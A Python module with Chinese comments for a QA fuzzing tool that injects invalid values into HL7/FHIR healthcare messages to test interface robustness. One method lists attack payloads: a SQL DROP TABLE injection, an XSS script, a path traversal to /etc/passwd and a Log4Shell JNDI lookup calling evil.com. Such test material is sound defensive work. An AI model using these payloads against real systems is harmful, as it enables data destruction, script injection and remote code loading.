"""
边界案例注入器
生成「故意违反 Schema 约束」的测试消息，用于 QA 测试接口的健壮性
"""

import random
from typing import Any, Dict, List, Optional

from ..hl7.schema_parser import HL7SchemaParser, FieldDef
from ..fhir.schema_parser import FHIRSchemaParser, ElementDefinition
from ..utils.errors import GenerationError


class BoundaryInjector:
    """边界案例注入器"""

    # 常见的超出范围枚举值
    INVALID_ENUM_VALUES = [
        "INVALID",
        "XXX",
        "999",
        "-1",
        "OUT_OF_RANGE",
        "TEST_VALUE",
        "",
        " ",
    ]

    # 超出长度测试数据
    LONG_STRINGS = [
        "A" * 1000,
        "A" * 5000,
        "此字段内容超出最大长度限制，用于测试系统的边界处理能力",
        "🎉" * 100,
        "\n\t\r" * 50,
    ]

    # 无效数据类型测试值
    INVALID_DATA_TYPES = {
        "NM": ["NotANumber", "12.34.56", "abc", "", "12E+99"],
        "ID": [12345, None, -1, "Y", "N", "invalid_status_code_extra_long_text"],
        "ST": [123, None, -999.99, [], {}],
        "DT": ["invalid-date", "20251332", "2025-02-30", "00-00-00", ""],
        "TS": ["invalid-timestamp", "20251332199999", ""],
        "CX": ["INVALID^TEST^VALUE", "12345", ""],
        "CE": ["INVALID^CE^CODE", "TEST999", ""],
    }

    def __init__(self, schema_type: str = "hl7"):
        self.schema_type = schema_type
        self.injection_count = 0

    def inject_missing_required(
        self,
        fields_or_elements: List[Any],
        current_values: Dict[str, Any]
    ) -> Dict[str, Any]:
        """
        缺失必填字段注入
        生成缺少 required 字段的消息
        """
        result = current_values.copy()
        missing_fields = []

        for field in fields_or_elements:
            if hasattr(field, 'required') and field.required:
                field_name = self._get_field_name(field)
                if field_name in result:
                    del result[field_name]
                    missing_fields.append(field_name)

        if missing_fields:
            self.injection_count += 1

        return result

    def inject_enum_overflow(
        self,
        fields_or_elements: List[Any],
        current_values: Dict[str, Any]
    ) -> Dict[str, Any]:
        """
        枚举范围溢出注入
        生成枚举值不在定义范围内的消息
        """
        result = current_values.copy()

        for field in fields_or_elements:
            if hasattr(field, 'enum_values') and field.enum_values:
                field_name = self._get_field_name(field)
                # 用无效值替换
                invalid_value = self._get_invalid_enum_value()
                result[field_name] = invalid_value
                self.injection_count += 1
                break

        return result

    def inject_length_overflow(
        self,
        fields_or_elements: List[Any],
        current_values: Dict[str, Any]
    ) -> Dict[str, Any]:
        """
        字段长度溢出注入
        生成超过最大长度的字段值
        """
        result = current_values.copy()

        for field in fields_or_elements:
            if hasattr(field, 'length') and field.length > 0:
                field_name = self._get_field_name(field)
                # 生成超过长度的字符串
                overflow_length = field.length + random.randint(10, 1000)
                result[field_name] = "X" * overflow_length
                self.injection_count += 1
                break

        return result

    def inject_data_type_mismatch(
        self,
        fields_or_elements: List[Any],
        current_values: Dict[str, Any]
    ) -> Dict[str, Any]:
        """
        数据类型错误注入
        生成类型不匹配（如字符串字段放入数字）的消息
        """
        result = current_values.copy()

        for field in fields_or_elements:
            if hasattr(field, 'data_type'):
                field_name = self._get_field_name(field)
                data_type = field.data_type

                if data_type in self.INVALID_DATA_TYPES:
                    result[field_name] = random.choice(self.INVALID_DATA_TYPES[data_type])
                else:
                    result[field_name] = random.choice([123, None, [], {}])

                self.injection_count += 1
                break

        return result

    def inject_cardinality_violation(
        self,
        fields_or_elements: List[Any],
        current_values: Dict[str, Any]
    ) -> Dict[str, Any]:
        """
        Cardinality 违反注入
        生成超过最大基数的重复字段
        """
        result = current_values.copy()

        for field in fields_or_elements:
            if hasattr(field, 'cardinality_max') and field.cardinality_max > 0:
                field_name = self._get_field_name(field)
                max_allowed = field.cardinality_max
                # 生成超过最大基数的重复字段
                overflow_count = max_allowed + random.randint(1, 5)
                result[field_name] = [f"value_{i}" for i in range(overflow_count)]
                self.injection_count += 1
                break

        return result

    def inject_reverse_reference(
        self,
        reference_fields: List[str],
        current_values: Dict[str, Any],
        invalid_id: Optional[str] = None
    ) -> Dict[str, Any]:
        """
        反向引用注入
        生成引用不存在的 ID
        """
        result = current_values.copy()

        if reference_fields:
            field_name = random.choice(reference_fields)
            # 引用一个不存在的 ID
            result[field_name] = invalid_id or f"NON-EXISTENT-ID-{random.randint(10000, 99999)}"
            self.injection_count += 1

        return result

    def inject_null_byte(
        self,
        fields_or_elements: List[Any],
        current_values: Dict[str, Any]
    ) -> Dict[str, Any]:
        """
        空字节注入
        在字符串字段中注入 null 字节
        """
        result = current_values.copy()

        for field in fields_or_elements:
            if hasattr(field, 'data_type') and field.data_type in ['ST', 'TX', 'FT']:
                field_name = self._get_field_name(field)
                result[field_name] = "ValidPrefix\0InjectedNullByte"
                self.injection_count += 1
                break

        return result

    def inject_sql_like_pattern(
        self,
        fields_or_elements: List[Any],
        current_values: Dict[str, Any]
    ) -> Dict[str, Any]:
        """
        SQL/JSON 注入模式注入
        测试接口对注入攻击的防护
        """
        result = current_values.copy()
        injection_patterns = [
            "'; DROP TABLE patients; --",
            '{"$gt": ""}',
            "<script>alert('XSS')</script>",
            "../../../etc/passwd",
            "${jndi:ldap://evil.com/a}",
        ]

        for field in fields_or_elements:
            if hasattr(field, 'data_type') and field.data_type in ['ST', 'TX']:
                field_name = self._get_field_name(field)
                result[field_name] = random.choice(injection_patterns)
                self.injection_count += 1
                break

        return result

    def inject_special_characters(
        self,
        fields_or_elements: List[Any],
        current_values: Dict[str, Any]
    ) -> Dict[str, Any]:
        """
        特殊字符注入
        测试接口对特殊字符的处理
        """
        result = current_values.copy()
        special_chars = [
            "\x00\x01\x02",
            "\u0000\u0001\u0002",
            "💊🚑💉🏥👨‍⚕️👩‍⚕️",
            "\u202E\u202D",  # Unicode 方向覆盖字符
            "\u200B" * 100,  # 零宽空格
        ]

        for field in fields_or_elements:
            if hasattr(field, 'data_type') and field.data_type in ['ST', 'TX']:
                field_name = self._get_field_name(field)
                result[field_name] = random.choice(special_chars)
                self.injection_count += 1
                break

        return result

    def apply_boundary_injections(
        self,
        fields_or_elements: List[Any],
        current_values: Dict[str, Any],
        injection_types: Optional[List[str]] = None
    ) -> Dict[str, Any]:
        """
        应用多个边界案例注入
        injection_types: ['missing_required', 'enum_overflow', 'length_overflow', ...]
        """
        if injection_types is None:
            injection_types = [
                'missing_required',
                'enum_overflow',
                'length_overflow',
                'data_type_mismatch',
            ]

        result = current_values.copy()

        for injection_type in injection_types:
            if injection_type == 'missing_required':
                result = self.inject_missing_required(fields_or_elements, result)
            elif injection_type == 'enum_overflow':
                result = self.inject_enum_overflow(fields_or_elements, result)
            elif injection_type == 'length_overflow':
                result = self.inject_length_overflow(fields_or_elements, result)
            elif injection_type == 'data_type_mismatch':
                result = self.inject_data_type_mismatch(fields_or_elements, result)
            elif injection_type == 'cardinality_violation':
                result = self.inject_cardinality_violation(fields_or_elements, result)
            elif injection_type == 'reverse_reference':
                result = self.inject_reverse_reference([], result)
            elif injection_type == 'null_byte':
                result = self.inject_null_byte(fields_or_elements, result)
            elif injection_type == 'sql_like_pattern':
                result = self.inject_sql_like_pattern(fields_or_elements, result)
            elif injection_type == 'special_characters':
                result = self.inject_special_characters(fields_or_elements, result)

        return result

    def _get_field_name(self, field: Any) -> str:
        """获取字段名称"""
        if hasattr(field, 'name'):
            return field.name
        elif hasattr(field, 'path'):
            return field.path.split('.')[-1]
        elif hasattr(field, 'position'):
            return str(field.position)
        else:
            return "unknown_field"

    def _get_invalid_enum_value(self) -> str:
        """获取一个无效的枚举值"""
        return random.choice(self.INVALID_ENUM_VALUES)

    def get_injection_count(self) -> int:
        """获取注入计数"""
        return self.injection_count

    def reset_injection_count(self):
        """重置注入计数"""
        self.injection_count = 0


def create_boundary_injector(schema_type: str = "hl7") -> BoundaryInjector:
    """创建边界案例注入器"""
    return BoundaryInjector(schema_type=schema_type)